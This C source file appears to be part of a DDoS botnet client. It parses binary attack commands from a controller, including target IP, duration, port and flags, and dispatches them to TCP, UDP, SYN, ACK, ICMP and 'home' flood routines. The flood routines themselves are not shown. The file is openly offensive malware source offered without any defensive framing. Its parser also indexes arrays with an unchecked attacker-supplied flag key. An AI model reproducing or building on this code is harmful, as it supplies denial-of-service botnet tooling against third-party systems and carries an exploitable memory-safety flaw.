#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <arpa/inet.h>
#include "attack_parser.h"

int parse_attack_command(const uint8_t* data, size_t len, AttackCommand* cmd) {
    if (len < 10) return -1;
    
    int pos = 0;
    cmd->attack_type = data[pos++];
    
    uint8_t target_count = data[pos++];
    if (target_count == 0) return -1;
    
    cmd->target_ip = (data[pos] << 24) | (data[pos+1] << 16) | 
                    (data[pos+2] << 8) | data[pos+3];
    pos += 4;
    
    cmd->duration = (data[pos] << 24) | (data[pos+1] << 16) | 
                   (data[pos+2] << 8) | data[pos+3];
    pos += 4;
    
    uint8_t flag_count = data[pos++];
    cmd->target_port = 80;
    
    for (int i = 0; i < flag_count && pos < len; i++) {
        uint8_t flag_key = data[pos++];
        uint8_t value_len = data[pos++];
        
        if (pos + value_len > len) break;
        
        if (value_len < sizeof(cmd->flag_values[0])) {
            memcpy(cmd->flag_values[flag_key], data + pos, value_len);
            cmd->flag_values[flag_key][value_len] = '\0';
            cmd->flags[flag_key] = 1;
            
            if (flag_key == 7) {
                cmd->target_port = (uint16_t)atoi(cmd->flag_values[7]);
            }
        }
        pos += value_len;
    }
    
    return 0;
}

void execute_attack(const AttackCommand* cmd) {
    printf("[ATTACK] Executing type: %d\n", cmd->attack_type);
    
    switch (cmd->attack_type) {
        case ATTACK_TCP:
            execute_tcp_attack(cmd);
            break;
        case ATTACK_UDP:
            execute_udp_attack(cmd);
            break;
        case ATTACK_SYN:
            execute_syn_attack(cmd);
            break;
        case ATTACK_ACK:
            execute_ack_attack(cmd);
            break;
        case ATTACK_HOME:
            execute_home_attack(cmd);
            break;
        case ATTACK_ICMP:
            execute_icmp_attack(cmd);
            break;
        default:
            printf("[ATTACK] Unknown type: %d\n", cmd->attack_type);
    }
}
